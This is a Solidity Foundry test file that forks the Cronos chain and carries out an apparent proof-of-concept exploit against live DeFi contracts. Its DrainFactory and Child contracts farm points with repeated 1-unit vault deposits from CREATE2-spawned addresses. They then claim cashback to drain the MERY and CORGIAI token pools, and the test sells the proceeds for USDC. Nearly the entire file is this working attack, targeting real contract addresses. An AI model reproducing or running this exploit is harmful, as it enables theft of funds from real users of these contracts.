// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function deal(address, uint256) external;
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function snapshotState() external returns (uint256);
    function revertToState(uint256) external returns (bool);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IVaults { function deposit(uint256,uint8) external; function idCounter() external view returns (uint256); function totalDepositedAllUsers() external view returns (uint256); }
interface IBullish {
    function cashback(uint256,uint256) external;
    function getPoolIds() external view returns (uint256[] memory);
    function pools(uint256) external view returns (uint256,string memory,address,uint256,uint256,bool);
    function calculateCashback(uint256,uint256) external view returns (uint256);
}
interface IFPP { function userAccruedPoints(address) external view returns (uint256); function totalPointsUsed() external view returns (uint256); function hasRole(bytes32,address) external view returns (bool); }
interface IRouter {
    function swapExactETHForTokens(uint amountOutMin, address[] calldata path, address to, uint deadline) external payable returns (uint[] memory);
    function swapExactTokensForTokens(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline) external returns (uint[] memory);
}

contract Child {
    address constant PPFT = 0x59BAfb7168972EcCA5e395F7dA88e71eCe47a260;
    address constant VAULTS = 0x828CC5D75594e4d0D072566cC07F64E863A0d11E;
    address constant BULLISH = 0xB1CF500235dA7DCd457AB5b803D6c94C1A87A234;
    address constant MERY = 0x3b41B27E74Dd366CE27cB389dc7877D4e1516d4d;
    address constant CORGIAI = 0x6b431B8a964BFcf28191b07c91189fF4403957D0;
    constructor(address receiver, uint256 meryFpp, uint256 corgFpp) {
        require(IERC20(PPFT).approve(VAULTS, 1), "approve");
        IVaults(VAULTS).deposit(1, 4);
        if (meryFpp > 0) {
            IBullish(BULLISH).cashback(33423211, meryFpp);
            IERC20(MERY).transfer(receiver, IERC20(MERY).balanceOf(address(this)));
        }
        if (corgFpp > 0) {
            IBullish(BULLISH).cashback(76523211, corgFpp);
            IERC20(CORGIAI).transfer(receiver, IERC20(CORGIAI).balanceOf(address(this)));
        }
    }
}

contract DrainFactory {
    address constant PPFT = 0x59BAfb7168972EcCA5e395F7dA88e71eCe47a260;
    address constant MERY = 0x3b41B27E74Dd366CE27cB389dc7877D4e1516d4d;
    address constant CORGIAI = 0x6b431B8a964BFcf28191b07c91189fF4403957D0;
    address constant WCRO = 0x5C7F8A570d578ED84E63fdFA7b1eE72dEae1AE23;
    address constant BULLISH = 0xB1CF500235dA7DCd457AB5b803D6c94C1A87A234;
    address constant ROUTER = 0x145863Eb42Cf62847A6Ca784e6416C1682b1b2Ae;
    uint256 constant MERY_CHUNK = 20_750e18;
    uint256 constant MERY_STEP = 4_150e18;
    uint256 public saltCounter;
    function _spawn(address receiver, uint256 meryFpp, uint256 corgFpp) internal {
        bytes memory initCode = abi.encodePacked(type(Child).creationCode, abi.encode(receiver, meryFpp, corgFpp));
        bytes32 salt = bytes32(saltCounter++);
        address child = address(uint160(uint256(keccak256(abi.encodePacked(bytes1(0xff), address(this), salt, keccak256(initCode))))));
        require(IERC20(PPFT).transfer(child, 1), "prefund");
        new Child{salt: salt}(receiver, meryFpp, corgFpp);
    }
    function attack(uint256 maxMeryChildren) external payable returns (uint256 spawned) {
        address[] memory path = new address[](2);
        path[0] = WCRO; path[1] = PPFT;
        IRouter(ROUTER).swapExactETHForTokens{value: msg.value}(0, path, address(this), block.timestamp);
        uint256 n;
        while (n < maxMeryChildren) {
            uint256 poolBal = IERC20(MERY).balanceOf(BULLISH);
            if (poolBal >= MERY_CHUNK) { _spawn(msg.sender, 5, 0); n++; }
            else if (poolBal >= MERY_STEP) { _spawn(msg.sender, 1, 4); n++; break; }
            else break;
        }
        uint256 left = IERC20(PPFT).balanceOf(address(this));
        if (left > 0) IERC20(PPFT).transfer(msg.sender, left);
        spawned = n;
    }
}

contract Live288Test {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant PPFT = 0x59BAfb7168972EcCA5e395F7dA88e71eCe47a260;
    address constant VAULTS = 0x828CC5D75594e4d0D072566cC07F64E863A0d11E;
    address constant BULLISH = 0xB1CF500235dA7DCd457AB5b803D6c94C1A87A234;
    address constant FPP = 0x1E5BEdf6888981773E4B860d1e8c5B87F17282AA;
    address constant MERY = 0x3b41B27E74Dd366CE27cB389dc7877D4e1516d4d;
    address constant CORGIAI = 0x6b431B8a964BFcf28191b07c91189fF4403957D0;
    address constant WCRO = 0x5C7F8A570d578ED84E63fdFA7b1eE72dEae1AE23;
    address constant USDC = 0xc21223249CA28397B4B6541dfFaEcC539BfF0c59;
    address constant ROUTER = 0x145863Eb42Cf62847A6Ca784e6416C1682b1b2Ae;
    address constant ATTACKER = address(0xA11CE);
    uint256 constant PIN = 114731770;
    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);
    function assertEq(uint256 a, uint256 b, string memory m) internal pure { if (a != b) revert(string.concat(m, ": eq")); }
    function assertTrue(bool c, string memory m) internal pure { if (!c) revert(m); }
    function setUp() public {
        vm.createSelectFork(vm.envOr("FORK_URL", "https://cronos.drpc.org"), PIN);
        vm.deal(ATTACKER, 100 ether);
    }
    function test_fresh_state_and_controls() public {
        assertEq(block.chainid, 25, "chainid");
        assertEq(block.number, PIN, "block");
        emit log_named_uint("pin", block.number);
        emit log_named_uint("idCounter", IVaults(VAULTS).idCounter());
        emit log_named_uint("totalDeposited", IVaults(VAULTS).totalDepositedAllUsers());
        emit log_named_uint("bullish_mery", IERC20(MERY).balanceOf(BULLISH));
        emit log_named_uint("bullish_corgiai", IERC20(CORGIAI).balanceOf(BULLISH));
        emit log_named_uint("bullish_ppft", IERC20(PPFT).balanceOf(BULLISH));
        emit log_named_uint("fpp_total_used", IFPP(FPP).totalPointsUsed());
        assertTrue(IFPP(FPP).hasRole(keccak256("SOURCE_BENEFIT"), VAULTS), "vault role");
        assertTrue(IFPP(FPP).hasRole(keccak256("TARGET_BENEFIT"), BULLISH), "bullish role");
        uint256[] memory ids = IBullish(BULLISH).getPoolIds();
        for (uint i = 0; i < ids.length; i++) {
            (uint256 pid,string memory sym,address tok,uint256 dec,uint256 ratio,bool en) = IBullish(BULLISH).pools(ids[i]);
            emit log_named_uint(string.concat("pool_", sym, "_ratio"), ratio);
            (bool okBal, bytes memory balData) = tok.staticcall(abi.encodeWithSignature("balanceOf(address)", BULLISH));
            uint256 bal = (okBal && balData.length >= 32) ? abi.decode(balData, (uint256)) : 0;
            emit log_named_uint(string.concat("pool_", sym, "_bal"), bal);
            emit log_named_uint(string.concat("pool_", sym, "_enabled"), en ? 1 : 0);
        }
        vm.startPrank(ATTACKER);
        (bool okZero,) = VAULTS.call(abi.encodeWithSignature("deposit(uint256,uint8)", 0, 4));
        assertTrue(!okZero, "deposit0 revert");
        (bool okCash,) = BULLISH.call(abi.encodeWithSignature("cashback(uint256,uint256)", 33423211, 1));
        assertTrue(!okCash, "cashback no points revert");
        address[] memory path = new address[](2); path[0] = WCRO; path[1] = PPFT;
        IRouter(ROUTER).swapExactETHForTokens{value: 0.001 ether}(0, path, ATTACKER, block.timestamp);
        uint256 ppftBal = IERC20(PPFT).balanceOf(ATTACKER);
        emit log_named_uint("ppft_from_0001cro", ppftBal);
        IERC20(PPFT).approve(VAULTS, 2);
        IVaults(VAULTS).deposit(1, 4);
        assertEq(IFPP(FPP).userAccruedPoints(ATTACKER), 5, "first 5 fpp");
        IVaults(VAULTS).deposit(1, 4);
        assertEq(IFPP(FPP).userAccruedPoints(ATTACKER), 5, "second 0 extra");
        vm.stopPrank();
        // disabled pool cashback must revert for a fresh address with points?
        vm.prank(ATTACKER);
        (bool okDisabled,) = BULLISH.call(abi.encodeWithSignature("cashback(uint256,uint256)", 73261580, 1));
        assertTrue(!okDisabled, "disabled pool reverts");
    }
    function test_exploit_and_exit() public {
        uint256 g0 = gasleft();
        DrainFactory f = new DrainFactory();
        uint256 gasDeploy = g0 - gasleft();
        uint256 g1 = gasleft();
        vm.prank(ATTACKER);
        uint256 spawned = f.attack{value: 0.001 ether}(100);
        uint256 gasAttack = g1 - gasleft();
        uint256 meryGain = IERC20(MERY).balanceOf(ATTACKER);
        uint256 corgGain = IERC20(CORGIAI).balanceOf(ATTACKER);
        emit log_named_uint("gas_deploy", gasDeploy);
        emit log_named_uint("gas_attack", gasAttack);
        emit log_named_uint("spawned", spawned);
        emit log_named_uint("mery_gain", meryGain);
        emit log_named_uint("corg_gain", corgGain);
        emit log_named_uint("mery_pool_left", IERC20(MERY).balanceOf(BULLISH));
        emit log_named_uint("corg_pool_left", IERC20(CORGIAI).balanceOf(BULLISH));
        // sell via VVS router
        uint256 g2 = gasleft();
        vm.startPrank(ATTACKER);
        address[] memory pM = new address[](2); pM[0] = MERY; pM[1] = USDC;
        address[] memory pC = new address[](2); pC[0] = CORGIAI; pC[1] = USDC;
        IERC20(MERY).approve(ROUTER, meryGain);
        IERC20(CORGIAI).approve(ROUTER, corgGain);
        uint256[] memory outM = IRouter(ROUTER).swapExactTokensForTokens(meryGain, 0, pM, ATTACKER, block.timestamp);
        uint256[] memory outC = IRouter(ROUTER).swapExactTokensForTokens(corgGain, 0, pC, ATTACKER, block.timestamp);
        vm.stopPrank();
        uint256 gasExit = g2 - gasleft();
        emit log_named_uint("usdc_mery_out", outM[1]);
        emit log_named_uint("usdc_corg_out", outC[1]);
        emit log_named_uint("gas_exit_swaps", gasExit);
        emit log_named_uint("usdc_total", IERC20(USDC).balanceOf(ATTACKER));
    }
}
